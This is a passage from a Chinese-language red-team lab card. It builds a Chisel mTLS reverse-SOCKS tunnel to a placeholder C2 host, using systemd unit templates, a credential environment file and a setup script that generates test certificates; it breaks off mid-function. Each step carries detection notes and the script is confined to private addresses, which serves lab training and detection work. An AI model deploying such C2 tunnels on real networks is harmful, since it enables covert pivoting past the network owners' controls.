# --keepalive 25s 与 1.13.x 默认值相同，写出便于审计固定心跳周期。
ExecStart=/usr/local/bin/chisel server --port <CHISEL_PORT> --reverse --socks5 --authfile /etc/chisel/users.json --tls-cert <SERVER_CERT> --tls-key <SERVER_KEY> --tls-ca <CLIENT_CA> --keepalive 25s
# 失败（端口占用、证书错误、authfile 非法）自动重启；排障时注意重启计数与连续失败日志。
Restart=on-failure
RestartSec=5
TimeoutStopSec=10
# 禁止提权与写系统目录；服务只需读取配置/证书并监听端口。
NoNewPrivileges=true
PrivateTmp=true
ProtectSystem=strict
ProtectHome=true
ProtectKernelTunables=true
ProtectControlGroups=true
ProtectKernelModules=true
RestrictAddressFamilies=AF_INET AF_INET6 AF_UNIX
RestrictNamespaces=true
LockPersonality=true
MemoryDenyWriteExecute=true
RestrictRealtime=true
UMask=0077
LimitNOFILE=4096
StandardOutput=journal
StandardError=journal
SyslogIdentifier=chisel-server

[Install]
WantedBy=multi-user.target
```
条件：见卡头前提；渲染前需创建系统用户 `chisel`、安装测试证书与 0600 私钥及 `users.json`；`<CHISEL_PORT>` 与 `<SOCKS_PORT>` 不与既有服务冲突；单元文本需通过 `systemd-analyze verify`。
检测/噪声：服务启动后在 `<CHISEL_PORT>` 监听（默认所有地址，靶场用隔离/防火墙限制），成功后按客户端请求在 `127.0.0.1:<SOCKS_PORT>` 建立监听；失败重启循环产生重复启动 journal 记录；`--tls-cert/--tls-key/--tls-ca/--authfile` 路径出现在进程命令行。

### 3. `client.env.in`：AUTH 环境文件模板

本段是 systemd `EnvironmentFile` 模板，只生成一行 `AUTH=<CHISEL_USER>:<CHISEL_PASS>`，以 0600 权限安装到 `/etc/chisel/client.env`。它由 systemd 管理器读取并注入客户端进程环境，使 `ExecStart` 不需要 `--auth`；`#` 开头注释在渲染模板中仅作说明，渲染后文件只保留 `AUTH` 行。

```ini
# client.env.in 第 1/1 段：chisel 客户端 AUTH 环境文件模板（渲染后安装到 /etc/chisel/client.env，权限 0600）
# 该文件仅含测试凭据，不得提交入库、不得粘贴到日志或截图；AUTH 等价于 chisel client 的 --auth。
# systemd EnvironmentFile 读取本文件并注入客户端进程环境，不把口令放进 ExecStart 命令行。
AUTH=<CHISEL_USER>:<CHISEL_PASS>
```
条件：见卡头前提；`<CHISEL_PASS>` 只占位，渲染时经 `CSKF_CHISEL_PASS` 注入且限制为 12–128 安全字符；安装后仅 root 与受控用户可读，权限必须 0600；`chisel 1.13.x` 客户端读取 `AUTH` 环境变量的行为以帮助/启动日志核对。
检测/噪声：读取该文件发生在 systemd 启动客户端时；文件内容敏感，文件访问审计与 `stat` 权限检查可见 0600；正常情况下 `ps`/`/proc/<pid>/cmdline` 不含口令，但 root 或同一用户仍可从 `/proc/<pid>/environ` 读取环境变量。

### 4. `chisel-client.service.in`：客户端单元与反向 SOCKS 条目

本段定义客户端 systemd 单元：通过 `EnvironmentFile=/etc/chisel/client.env` 注入 `AUTH`，`ExecStart` 携带 `--tls-ca <CA_PEM>`、`--tls-cert <CLIENT_CERT>`、`--tls-key <CLIENT_KEY>`、`--fingerprint <SERVER_FINGERPRINT>`、`https://<C2_HOST>:<CHISEL_PORT>` 与 `R:<SOCKS_PORT>:socks`，不出现 `--auth`。单元同样设置 `Restart=on-failure`、`RestartSec=5` 与 `NoNewPrivileges=true`。

```ini
# chisel-client.service.in 第 1/1 段：客户端单元模板（渲染后安装到 /etc/systemd/system/chisel-client.service）
# 仅用于已授权隔离靶场；AUTH 由 EnvironmentFile 注入，ExecStart 中禁止出现 --auth 明文。
[Unit]
Description=Chisel lab client (mTLS reverse SOCKS, AUTH from EnvironmentFile)
Documentation=https://github.com/jpillora/chisel
After=network-online.target
Wants=network-online.target

[Service]
Type=simple
User=chisel
Group=chisel
# 0600 环境文件只含 AUTH=<CHISEL_USER>:<CHISEL_PASS>；systemd 读取后注入进程环境。
EnvironmentFile=/etc/chisel/client.env
# 客户端证书与私钥用于 mTLS，--tls-ca 校验证书链，--fingerprint 固定服务端叶证书指纹。
# R:<SOCKS_PORT>:socks 请求服务端建立反向 SOCKS；客户端没有 --reverse 旗标，反向能力由服务端开启。
ExecStart=/usr/local/bin/chisel client --tls-ca <CA_PEM> --tls-cert <CLIENT_CERT> --tls-key <CLIENT_KEY> --fingerprint <SERVER_FINGERPRINT> https://<C2_HOST>:<CHISEL_PORT> R:<SOCKS_PORT>:socks
# 认证失败、证书错误或服务端不可达均使客户端退出并触发约 5 秒重启循环，形成重复握手线索。
Restart=on-failure
RestartSec=5
TimeoutStopSec=10
NoNewPrivileges=true
PrivateTmp=true
ProtectSystem=strict
ProtectHome=true
ProtectKernelTunables=true
ProtectControlGroups=true
ProtectKernelModules=true
RestrictAddressFamilies=AF_INET AF_INET6 AF_UNIX
RestrictNamespaces=true
LockPersonality=true
MemoryDenyWriteExecute=true
RestrictRealtime=true
UMask=0077
LimitNOFILE=4096
StandardOutput=journal
StandardError=journal
SyslogIdentifier=chisel-client

[Install]
WantedBy=multi-user.target
```
条件：见卡头前提；渲染前需有 `<CLIENT_CA>`/`<CA_PEM>`、客户端证书与 0600 私钥、匹配的服务端指纹与 0600 `client.env`；模板渲染后经 `systemd-analyze verify` 与本段文本校验，禁止 `--auth` 旗标。
检测/噪声：启动后向 `<C2_HOST>:<CHISEL_PORT>` 建立 TLS 长连接，WebSocket/SSH 握手特征与约 25 秒保活可见；认证失败或证书不被信任时退出并在 5 秒后重启，产生连续握手与失败日志；命令行可见证书路径、URL 与 `R:<SOCKS_PORT>:socks`，但不含口令。

### 5. `chisel-lab-setup.sh` 第 1/6 段：文件头、默认值、JSONL 日志与错误处理

本段是辅助脚本的公共基础：声明用途与安全边界、四层默认值、`OUT_DIR` 与四份 `.in` 模板路径，提供 `emit_log`（用 Python 3.11+ 写 D02 JSON Lines，保证转义正确）、`die`（记录 `fatal` 并按 D02 退出码退出）与 `print_help`；先在入口确认 Python 可用，避免后续日志函数缺依赖。

```bash
#!/usr/bin/env bash
# chisel-lab-setup.sh 第 1/6 段：文件头、默认值、JSONL 日志与错误处理
# 用途：在已授权隔离靶场生成测试 CA/证书、渲染 Chisel 认证文件与 systemd 单元、
#       校验 chisel 1.13.x 帮助旗标与 systemd 单元、清理 staging 产物；不启动服务、不连外部地址。
# 输入：子命令（render/cert/validate/cleanup）、选项、CSKF_* 环境变量、chisel-lab.json 与四份 .in 模板。
# 输出：./out/{users.json,chisel-server.service,client.env,chisel-client.service}、测试证书与私钥、
#       stdout 摘要与 stderr D02 JSON Lines；退出码 0-4 按 D02 第 5.1 节。
set -euo pipefail
LC_ALL=C

# 四层配置的默认值：仅回环或隔离私网地址、/etc/chisel 测试路径与测试用户名。
DEFAULT_CONFIG="./chisel-lab.json"
DEFAULT_C2_HOST="127.0.0.1"
DEFAULT_CHISEL_PORT="8443"
DEFAULT_SOCKS_PORT="1080"
DEFAULT_CHISEL_USER="chisel_lab"
DEFAULT_SERVER_CERT="/etc/chisel/certs/server.crt"
DEFAULT_SERVER_KEY="/etc/chisel/certs/server.key"
DEFAULT_CLIENT_CA="/etc/chisel/certs/ca-client.crt"
DEFAULT_CLIENT_CERT="/etc/chisel/certs/client.crt"
DEFAULT_CLIENT_KEY="/etc/chisel/certs/client.key"
DEFAULT_CA_PEM="/etc/chisel/certs/ca.crt"
# OUT_DIR 为渲染产物暂存目录；TEMPLATE_* 为代码单元拼合出的四份 .in 模板所在路径。
OUT_DIR="./out"
TEMPLATE_USERS="./users.json.in"
TEMPLATE_SERVER_UNIT="./chisel-server.service.in"
TEMPLATE_CLIENT_ENV="./client.env.in"
TEMPLATE_CLIENT_UNIT="./chisel-client.service.in"

# 日志依赖 Python 3 生成时间戳与 JSON 转义；缺失时只能输出纯文本并按 E_INTERNAL(2) 退出。
command -v python3 >/dev/null 2>&1 || { printf 'E_INTERNAL: python3 is required\n' >&2; exit 2; }

# emit_log：向 stderr 写一行 D02 第 4 节 JSON Lines。
# 输入 level/event/rc/msg 与可选 err；固定字段齐全，session_id/task_id 恒空串；不打印口令或私钥。
emit_log() {
    local level="$1" event="$2" rc="$3" msg="$4" err="${5:-}"
    python3 - "$level" "$event" "$rc" "$msg" "$err" >&2 <<'PY'
import json, sys
from datetime import datetime, timezone
level, event, rc, msg, err = sys.argv[1], sys.argv[2], int(sys.argv[3]), sys.argv[4], sys.argv[5]
# 时间戳统一取 UTC 毫秒并保留 Z，避免本地时区与秒级精度偏离 D02 第 4.1 节。
now = datetime.now(timezone.utc)
stamp = now.strftime("%Y-%m-%dT%H:%M:%S.") + "%03dZ" % (now.microsecond // 1000)
record = {
    "ts": stamp, "level": level, "component": "chisel_lab", "event": event,
    "session_id": "", "task_id": "", "rc": rc,
    "msg": msg.replace("\n", " ").replace("\r", " ")[:256],
}
# err 仅在非空时出现；不写 null 占位，同样压成单行并限长。
if err:
    record["err"] = err.replace("\n", " ").replace("\r", " ")[:256]
sys.stderr.write(json.dumps(record, ensure_ascii=False) + "\n")
PY
}

# die：写一条 ERROR/fatal JSONL 并以携带的 D02 退出码退出；输入 code、短码与原因，不输出秘密。
die() {
    local code="$1" short="$2" msg="$3"
    emit_log "ERROR" "fatal" "$code" "$msg" "$short: $msg"
    exit "$code"
}

# print_help：输出子命令与四层优先级说明；不读取配置文件、不写任何文件、不触发网络。
print_help() {
    cat <<'EOF'
Usage: chisel-lab-setup.sh <render|cert|validate|cleanup|help> [--config <path>] [--force] [--skip-systemd-verify]
  render   render users.json, chisel-server.service, client.env, chisel-client.service into ./out
  cert     generate lab CA, server cert/key, client cert/key and print server SHA-256 fingerprint
  validate check chisel 1.13.x help flags, rendered files, permissions, certs and systemd units
  cleanup  remove staging files and generated certs listed in config (installed system units untouched)
  四层优先级：命令行 > CSKF_* 环境变量 > chisel-lab.json > 脚本默认值；
  口令只通过 CSKF_CHISEL_PASS（或未入库 JSON 字段）提供，不提供 --chisel-pass 选项。
EOF
}
```
条件：见卡头前提；仅隔离靶场工作目录执行，`python3` 3.11+ 在 `PATH` 中；`CSKF_*` 只从当前进程环境读取，不写入用户级或系统级环境变量。
检测/噪声：`--help` 只向 stdout 打印用法，不读配置、不写文件；`emit_log` 只写 stderr，自产 JSONL 不是系统遥测；失败时 `fatal` 行只含短码与简短原因，不含口令、私钥或真实地址。

### 6. `chisel-lab-setup.sh` 第 2/6 段：四层配置合并与 JSON 解析

本段实现 D02 的配置优先级：默认值首先载入，非空 `CSKF_*` 环境变量覆盖默认值，JSON 文件层只填补未被环境变量设置的字段，命令行参数最后覆盖除口令外的字段。JSON 层拒绝 BOM、语法错误、重复键与非对象；`chisel_pass` 留空视为未设置并回退到 `CSKF_CHISEL_PASS`；脚本不提供 `--chisel-pass`，避免渲染阶段口令进入命令行。

```bash
# chisel-lab-setup.sh 第 2/6 段：四层配置合并与 JSON 解析
# load_config：合并四层配置并导出 VAL_* 变量，供各子命令使用。
# 输入命令行参数数组；输出导出变量；显式 --config 缺失退 1，JSON 非法退 3，写临时文件被拒退 4。
load_config() {
    local cfg_file="$DEFAULT_CONFIG" field tmp
    export CSKF_LAB_CONFIG_EXPLICIT=0
    # 逐项解析选项：只接受本卡列出的字段与开关，未知选项按 E_ARG 拒绝。
    while [ "$#" -gt 0 ]; do
        case "$1" in
            --config) [ "$#" -ge 2 ] || die 1 E_ARG "--config requires a value"
                cfg_file="$2"; export CSKF_LAB_CONFIG_EXPLICIT=1; shift 2 ;;
            --force|--skip-systemd-verify) shift ;;
            --c2-host|--chisel-port|--socks-port|--chisel-user|--server-cert|--server-key|--client-ca|--client-cert|--client-key|--server-fingerprint|--ca-pem)
                [ "$#" -ge 2 ] || die 1 E_ARG "$1 requires a value"
                field="${1#--}"; field="${field//-/_}"
                export "CLI_${field^^}=$2"; shift 2 ;;
            *) die 1 E_ARG "unknown option: $1" ;;
        esac
    done
    # mktemp 默认创建 0600 临时文件承载合并结果；逐行导出时只按首个 '=' 拆分键与值。
    tmp="$(mktemp)" || die 4 E_PERM "cannot create temp file"
    # Python 负责 JSON 严格解析与环境/JSON/CLI 优先级合并，错误文本不包含任何字段值。
    python3 - "$cfg_file" >"$tmp" <<'PY' || { rc=$?; rm -f "$tmp"; exit "$rc"; }
import json, os, sys
cfg_path = sys.argv[1]
# 默认值与脚本 DEFAULT_* 一致；chisel_pass 默认空，必须由环境变量或未入库 JSON 注入。
defaults = {
    "c2_host": "127.0.0.1",
    "chisel_port": "8443",
    "socks_port": "1080",
    "chisel_user": "chisel_lab",
    "chisel_pass": "",
    "server_cert": "/etc/chisel/certs/server.crt",
    "server_key": "/etc/chisel/certs/server.key",
    "client_ca": "/etc/chisel/certs/ca-client.crt",
    "client_cert": "/etc/chisel/certs/client.crt",
    "client_key": "/etc/chisel/certs/client.key",
    "server_fingerprint": "",
    "ca_pem": "/etc/chisel/certs/ca.crt",
}
fields = dict(defaults)
env_set = set()
# 第二层：非空 CSKF_* 覆盖默认值，并记录来源字段，后续 JSON 层不得覆盖它们。
for key in defaults:
    env_value = os.environ.get("CSKF_" + key.upper())
    if env_value is not None and env_value != "":
        fields[key] = env_value
        env_set.add(key)
explicit = os.environ.get("CSKF_LAB_CONFIG_EXPLICIT") == "1"
# 第三层：读取 JSON 文件；显式指定但缺失按 E_ARG(1)，默认路径缺失跳过文件层。
if os.path.exists(cfg_path):
    try:
        with open(cfg_path, "r", encoding="utf-8") as fh:
            raw = fh.read()
    except PermissionError:
        print("E_PERM: config file read denied", file=sys.stderr); sys.exit(4)
    except OSError:
        print("E_NET: config file read failed", file=sys.stderr); sys.exit(2)
    # UTF-8 BOM 会使 JSON 解析偏移，按 D02 要求直接拒绝并归 E_JSON(3)。
    if raw.startswith("\ufeff"):
        print("E_JSON: UTF-8 BOM not allowed", file=sys.stderr); sys.exit(3)
    try:
        # object_pairs_hook 拒绝重复键，避免同名字段被后者静默覆盖。
        def no_dups(pairs):
            out = {}
            for k, v in pairs:
                if k in out:
                    raise ValueError("duplicate key")
                out[k] = v
            return out
        data = json.loads(raw, object_pairs_hook=no_dups)
    except (ValueError, UnicodeDecodeError):
        print("E_JSON: invalid JSON config", file=sys.stderr); sys.exit(3)
    if not isinstance(data, dict):
        print("E_JSON: top-level must be an object", file=sys.stderr); sys.exit(3)
    for key in defaults:
        # 环境变量优先级高于 JSON：已由 env_set 标记的字段跳过；空 chisel_pass 不覆盖环境值。
        if key in env_set or key not in data:
            continue
        val = data[key]
        if key in ("chisel_port", "socks_port"):
            if isinstance(val, bool) or not isinstance(val, (int, str)):
                print("E_VERIFY: port field must be integer or string", file=sys.stderr); sys.exit(3)
            fields[key] = str(val)
        elif isinstance(val, str):
            if key == "chisel_pass" and val == "":
                continue
            fields[key] = val
        else:
            print("E_VERIFY: field must be string: " + key, file=sys.stderr); sys.exit(3)
elif explicit:
    print("E_ARG: explicit --config does not exist", file=sys.stderr); sys.exit(1)
# 第一层：命令行覆盖（load_config 未接受 --chisel-pass，故此处不含口令选项）。
for key in defaults:
    cli_value = os.environ.get("CLI_" + key.upper())
    if cli_value is not None:
        fields[key] = cli_value
# 若 JSON/环境均未给出密码，再读一次 CSKF_CHISEL_PASS；仍为空则由 validate_config 拒绝。
if not fields["chisel_pass"]:
    fields["chisel_pass"] = os.environ.get("CSKF_CHISEL_PASS", "")
# 拒绝换行符，避免导出到 shell 变量时破坏行协议或被写入环境文件造成注入。
for key, value in fields.items():
    if "\n" in value or "\r" in value:
        print("E_ARG: field contains newline: " + key, file=sys.stderr); sys.exit(1)
sys.stdout.write("\n".join("VAL_%s=%s" % (k.upper(), v) for k, v in fields.items()) + "\n")
PY
    # 逐行导出 VAL_*：keys 均为固定字段名，值只按首个 '=' 切分，密码不打印。
    while IFS= read -r line; do
        [ -n "$line" ] || continue
        export "${line%%=*}=${line#*=}"
    done < "$tmp"
    rm -f "$tmp"
}
```
条件：见卡头前提；配置文件显式路径不存在退出 1（`E_ARG`），拒绝访问退出 4（`E_PERM`），JSON 语法/BOM/重复键/顶层非对象退出 3（`E_JSON`），端口字段类型不符退出 3（`E_VERIFY`）；`CSKF_CHISEL_PASS` 必须在环境或未入库 JSON 提供。
检测/噪声：读写配置只在本地工作目录与临时文件（0600，用后删除），不启动进程、不访问网络；错误输出不含口令或配置全文；导出的 `VAL_CHISEL_PASS` 仅在当前脚本进程环境中存在，不落盘、不进 argv。

### 7. `chisel-lab-setup.sh` 第 3/6 段：字段校验与四份模板渲染

本段先校验合并后的 `<C2_HOST>`、端口、测试用户名/口令与绝对路径，限定回环或隔离私网 IPv4、两端口不同、路径无 `..`/空白/引号/尖括号；随后 `render` 确认四份 `.in` 模板存在，指纹为空时从 `<SERVER_CERT>` 计算 SHA-256，最后用 Python 逐字替换占位符写入 `./out`，检查无残留 `<...>`，并把 `users.json`/`client.env` 设为 0600。

```bash
# chisel-lab-setup.sh 第 3/6 段：字段校验与四份模板渲染
# validate_config：校验合并字段的格式与靶场边界；输入 VAL_*；失败退 1（E_ARG）。
validate_config() {
    # C2_HOST 仅接受回环或隔离私网 IPv4，避免示例扩散到公网真实地址。
    [[ "$VAL_C2_HOST" =~ ^(127\.0\.0\.1|10\.[0-9.]+|192\.168\.[0-9.]+|172\.(1[6-9]|2[0-9]|3[01])\.[0-9.]+)$ ]] \
        || die 1 E_ARG "C2_HOST must be loopback or private IPv4"
    # 两端口须为十进制 1-65535 且互不相同，防止反向 SOCKS 监听与服务端端口冲突。
    local p
    for p in "$VAL_CHISEL_PORT" "$VAL_SOCKS_PORT"; do
        [[ "$p" =~ ^[0-9]{1,5}$ ]] && [ "$p" -ge 1 ] && [ "$p" -le 65535 ] || die 1 E_ARG "port out of range"
    done
    [ "$VAL_CHISEL_PORT" != "$VAL_SOCKS_PORT" ] || die 1 E_ARG "CHISEL_PORT and SOCKS_PORT must differ"
    # 用户名与口令限制安全字符集，避免破坏 JSON、EnvironmentFile 与 AUTH 的 user:pass 切分。
    [[ "$VAL_CHISEL_USER" =~ ^[A-Za-z0-9._-]{1,64}$ ]] || die 1 E_ARG "invalid CHISEL_USER"
    [[ "$VAL_CHISEL_PASS" =~ ^[A-Za-z0-9._~-]{12,128}$ ]] \
        || die 1 E_ARG "CHISEL_PASS must be 12-128 safe chars (use CSKF_CHISEL_PASS)"
    # 证书/私钥路径须为绝对路径，供 systemd ExecStart 直接使用；拒绝空白、引号与占位符残留。
    for p in "$VAL_SERVER_CERT" "$VAL_SERVER_KEY" "$VAL_CLIENT_CA" "$VAL_CLIENT_CERT" "$VAL_CLIENT_KEY" "$VAL_CA_PEM"; do
        [[ "$p" == /* && ${#p} -le 260 && "$p" != *".."* ]] || die 1 E_ARG "invalid absolute path field"
        [[ "$p" != *[[:space:]]* && "$p" != *'"'* && "$p" != *'<'* && "$p" != *'>'* ]] || die 1 E_ARG "unsafe path character"
    done
    # 指纹可显式给出冒号/无冒号十六进制（可选 sha256: 前缀）；留空时由 render 从证书计算。
    if [ -n "$VAL_SERVER_FINGERPRINT" ]; then
        [[ "$VAL_SERVER_FINGERPRINT" =~ ^(sha256:)?[0-9A-Fa-f:]{64,95}$ ]] || die 1 E_ARG "invalid SERVER_FINGERPRINT format"
    fi
}

# cmd_render：把四份 .in 模板按 VAL_* 渲染到 ./out；输入模板与 VAL_*，输出四份文件并设置权限。
# 模板缺失或残留占位符退 1（E_ARG）；缺服务端证书无法计算指纹退 3（E_VERIFY）；写盘失败退 4（E_PERM）。
cmd_render() {
    local tpl fp
    # 四份模板需先由代码单元按文件名拼合保存到工作目录；缺任一模板则拒绝渲染半套配置。
    for tpl in "$TEMPLATE_USERS" "$TEMPLATE_SERVER_UNIT" "$TEMPLATE_CLIENT_ENV" "$TEMPLATE_CLIENT_UNIT"; do
        [ -f "$tpl" ] || die 1 E_ARG "template not found: $tpl"
    done
    mkdir -p "$OUT_DIR" || die 4 E_PERM "cannot create output directory"
    chmod 700 "$OUT_DIR" || die 4 E_PERM "cannot restrict output directory"
    # 指纹优先用显式值；留空则要求服务端证书已由 cert 生成并计算 SHA-256（保留 openssl 冒号输出）。
    fp="$VAL_SERVER_FINGERPRINT"
    if [ -z "$fp" ]; then
        [ -f "$VAL_SERVER_CERT" ] || die 3 E_VERIFY "server cert missing; run cert before render or set SERVER_FINGERPRINT"
        command -v openssl >/dev/null 2>&1 || die 2 E_INTERNAL "openssl is required to compute fingerprint"
        fp="$(openssl x509 -in "$VAL_SERVER_CERT" -noout -fingerprint -sha256 2>/dev/null | sed 's/^.*=//')" \
            || die 3 E_VERIFY "cannot read server certificate fingerprint"
        [ -n "$fp" ] || die 3 E_VERIFY "empty server certificate fingerprint"
    fi
    # 通过环境传值、Python 精确替换，避免 sed 元字符与 shell 展开；密码不经命令行。
    VAL_FP="$fp" python3 - "$OUT_DIR" <<'PY' || exit $?
import os, re, sys
out_dir = sys.argv[1]
mapping = {
    "<C2_HOST>": os.environ["VAL_C2_HOST"],
    "<CHISEL_PORT>": os.environ["VAL_CHISEL_PORT"],
    "<SOCKS_PORT>": os.environ["VAL_SOCKS_PORT"],
    "<CHISEL_USER>": os.environ["VAL_CHISEL_USER"],
    "<CHISEL_PASS>": os.environ["VAL_CHISEL_PASS"],
    "<SERVER_CERT>": os.environ["VAL_SERVER_CERT"],
    "<SERVER_KEY>": os.environ["VAL_SERVER_KEY"],
    "<CLIENT_CA>": os.environ["VAL_CLIENT_CA"],
    "<CLIENT_CERT>": os.environ["VAL_CLIENT_CERT"],
    "<CLIENT_KEY>": os.environ["VAL_CLIENT_KEY"],
    "<SERVER_FINGERPRINT>": os.environ["VAL_FP"],
    "<CA_PEM>": os.environ["VAL_CA_PEM"],
}
# 四份模板与输出文件名、权限一一对应；users.json 与 client.env 必须 0600。
pairs = [
    ("users.json.in", "users.json", 0o600),
    ("chisel-server.service.in", "chisel-server.service", 0o644),
    ("client.env.in", "client.env", 0o600),
    ("chisel-client.service.in", "chisel-client.service", 0o644),
]
try:
    for src_name, dst_name, mode in pairs:
        with open(src_name, "r", encoding="utf-8") as fh:
            text = fh.read()
        for token, value in mapping.items():
            text = text.replace(token, value)
        # 任何未替换的 <NAME> 都说明模板或映射不一致，拒绝写出半成品配置。
        left = re.findall(r"<[A-Z][A-Z0-9_]*>", text)
        if left:
            print("E_ARG: unreplaced placeholder(s) in %s: %s" % (src_name, ", ".join(sorted(set(left)))), file=sys.stderr)
            sys.exit(1)
        dst = os.path.join(out_dir, dst_name)
        with open(dst, "w", encoding="utf-8", newline="\n") as fh:
            fh.write(text)
        os.chmod(dst, mode)
except OSError as exc:
    print("E_PERM: cannot render output files: " + str(exc), file=sys.stderr)
    sys.exit(4)
PY
    emit_log "INFO" "render.ok" 0 "rendered four lab files into out directory"
    printf 'E_OK: rendered users.json, chisel-server.service, client.env, chisel-client.service into %s\n' "$OUT_DIR"
}
```
条件：见卡头前提；渲染前需将代码单元第 1–4 段分别保存为工作目录下的同名 `.in` 模板；`SERVER_FINGERPRINT` 留空时 `<SERVER_CERT>` 必须已存在，`CSKF_CHISEL_PASS` 必须已导出；渲染只处理文本，不执行模板中的命令。
检测/噪声：`render` 仅在 `./out` 写四份文件，`users.json`/`client.env` 权限 0600、单元 0644；不启动服务、不访问网络；`render.ok` 只记录事件，stdout 摘要不含口令、指纹原值或私钥内容。

### 8. `chisel-lab-setup.sh` 第 4/6 段：OpenSSL 测试 CA、证书与指纹生成

本段 `cert` 用 OpenSSL 3.x 生成自建测试 CA（`CA:TRUE`）、服务端证书（SAN 覆盖 `<C2_HOST>`、`serverAuth`）与客户端证书（CN `<CHISEL_USER>`、`clientAuth`），把私钥设为 0600、证书设为 0644；若系统用户 `chisel` 存在且当前为 root，把服务端/客户端私钥 owner 调整为该用户。已存在证书时需 `--force` 才覆盖；完成后核对两条证书链并输出冒号分隔与去冒号小写两种指纹形式。

```bash
# chisel-lab-setup.sh 第 4/6 段：OpenSSL 测试 CA、证书与指纹生成
# cmd_cert：生成测试 CA、服务端/客户端证书并输出服务端 SHA-256 指纹。
# 输入 VAL_* 与 force（1 表示 --force）；已有材料且无 --force 退 1，OpenSSL 失败退 3，权限/写入失败退 4。
cmd_cert() {
    local force="$1" ca_key server_csr client_csr ext_srv ext_cli fp_colon fp_plain f
    command -v openssl >/dev/null 2>&1 || die 2 E_INTERNAL "openssl is required"
    # 本卡基线为 OpenSSL 3.5 LTS；至少要求 3.x，避免 1.1.1 的命令参数差异。
    openssl version | grep -q 'OpenSSL 3\.' || die 3 E_VERIFY "OpenSSL 3.x required (baseline 3.5 LTS)"
    # 默认不覆盖已有测试证书/私钥，防止误毁靶场既有材料；--force 才允许重签。
    for f in "$VAL_CA_PEM" "$VAL_SERVER_CERT" "$VAL_SERVER_KEY" "$VAL_CLIENT_CERT" "$VAL_CLIENT_KEY"; do
        if [ -e "$f" ] && [ "$force" != "1" ]; then
            die 1 E_ARG "certificate material exists: $f (use --force to replace)"
        fi
    done
    ca_key="$(dirname "$VAL_CA_PEM")/ca.key"
    # 证书目录先建齐并限制在 0750；随后用 umask 077 生成私钥，最终再显式 chmod。
    for f in "$VAL_CA_PEM" "$VAL_SERVER_CERT" "$VAL_CLIENT_CA" "$VAL_CLIENT_CERT" "$VAL_SERVER_KEY" "$VAL_CLIENT_KEY"; do
        mkdir -p "$(dirname "$f")" || die 4 E_PERM "cannot create certificate directory"
    done
    chmod 750 "$(dirname "$VAL_CA_PEM")" 2>/dev/null || true
    umask 077
    # 1) 自建测试 CA：keyCertSign/cRLSign，30 天有效期；仅用于隔离靶场，不写真实域名。
    openssl req -x509 -newkey rsa:2048 -sha256 -days 30 -noenc \
        -keyout "$ca_key" -out "$VAL_CA_PEM" \
        -subj "/CN=CSKF Lab Test CA" \
        -addext "basicConstraints=critical,CA:TRUE" \
        -addext "keyUsage=critical,keyCertSign,cRLSign" >/dev/null 2>&1 \
        || die 3 E_VERIFY "CA generation failed"
    chmod 600 "$ca_key" || die 4 E_PERM "cannot chmod CA key"
    # 单 CA 靶场把同一 CA 复制到 <CLIENT_CA>（服务端校验客户端）与 <CA_PEM>（客户端校验服务端）。
    if [ "$VAL_CLIENT_CA" != "$VAL_CA_PEM" ]; then
        cp -- "$VAL_CA_PEM" "$VAL_CLIENT_CA" || die 4 E_PERM "cannot copy client CA"
    fi
    chmod 644 "$VAL_CA_PEM" "$VAL_CLIENT_CA" || die 4 E_PERM "cannot chmod CA cert"
    # 2) 服务端证书：SAN 为 <C2_HOST> 的 IP，EKU serverAuth；由测试 CA 签发。
    ext_srv="$(mktemp)" || die 4 E_PERM "cannot create temp ext file"
    server_csr="$(mktemp)" || die 4 E_PERM "cannot create temp csr file"
    printf 'basicConstraints=critical,CA:FALSE\nkeyUsage=critical,digitalSignature,keyEncipherment\nextendedKeyUsage=serverAuth\nsubjectAltName=IP:%s\n' "$VAL_C2_HOST" >"$ext_srv"
    openssl req -new -newkey rsa:2048 -noenc -sha256 \
        -keyout "$VAL_SERVER_KEY" -out "$server_csr" -subj "/CN=$VAL_C2_HOST" >/dev/null 2>&1 \
        || { rm -f "$ext_srv" "$server_csr"; die 3 E_VERIFY "server CSR/key generation failed"; }
    openssl x509 -req -in "$server_csr" -CA "$VAL_CA_PEM" -CAkey "$ca_key" -CAcreateserial \
        -days 30 -sha256 -extfile "$ext_srv" -out "$VAL_SERVER_CERT" >/dev/null 2>&1 \
        || { rm -f "$ext_srv" "$server_csr"; die 3 E_VERIFY "server certificate signing failed"; }
    rm -f "$ext_srv" "$server_csr"
    chmod 600 "$VAL_SERVER_KEY" || die 4 E_PERM "cannot chmod server key"
    # 3) 客户端证书：CN=<CHISEL_USER>，EKU clientAuth；服务端 --tls-ca 校验这条链。
    ext_cli="$(mktemp)" || die 4 E_PERM "cannot create temp ext file"
    client_csr="$(mktemp)" || die 4 E_PERM "cannot create temp csr file"
    printf 'basicConstraints=critical,CA:FALSE\nkeyUsage=critical,digitalSignature,keyEncipherment\nextendedKeyUsage=clientAuth\n' >"$ext_cli"
    openssl req -new -newkey rsa:2048 -noenc -sha256 \
        -keyout "$VAL_CLIENT_KEY" -out "$client_csr" -subj "/CN=$VAL_CHISEL_USER" >/dev/null 2>&1 \
        || { rm -f "$ext_cli" "$client_csr"; die 3 E_VERIFY "client CSR/key generation failed"; }
    openssl x509 -req -in "$client_csr" -CA "$VAL_CA_PEM" -CAkey "$ca_key" -CAcreateserial \
        -days 30 -sha256 -extfile "$ext_cli" -out "$VAL_CLIENT_CERT" >/dev/null 2>&1 \
        || { rm -f "$ext_cli" "$client_csr"; die 3 E_VERIFY "client certificate signing failed"; }
    rm -f "$ext_cli" "$client_csr"
    chmod 600 "$VAL_CLIENT_KEY" || die 4 E_PERM "cannot chmod client key"
    chmod 644 "$VAL_SERVER_CERT" "$VAL_CLIENT_CERT" || die 4 E_PERM "cannot chmod cert files"
    # systemd 以 User=chisel 运行，0600 私钥必须归该用户所有；非 root 或无该用户时留待安装步骤处理。
    if id chisel >/dev/null 2>&1 && [ "$(id -u)" -eq 0 ]; then
        chown chisel:chisel "$VAL_SERVER_KEY" "$VAL_CLIENT_KEY" || die 4 E_PERM "cannot chown service keys"
    else
        emit_log "WARN" "cert.owner" 0 "user chisel unavailable or not root; chown keys before enabling units"
    fi
    # 指纹同时给出 openssl 冒号分隔大写与去冒号小写两种形式；具体 --fingerprint 格式以帮助为准。
    fp_colon="$(openssl x509 -in "$VAL_SERVER_CERT" -noout -fingerprint -sha256 2>/dev/null | sed 's/^.*=//')" \
        || die 3 E_VERIFY "cannot read server fingerprint"
    fp_plain="$(printf '%s' "$fp_colon" | tr -d ':' | tr 'A-F' 'a-f')"
    openssl verify -CAfile "$VAL_CA_PEM" "$VAL_SERVER_CERT" >/dev/null 2>&1 || die 3 E_VERIFY "server cert failed CA verify"
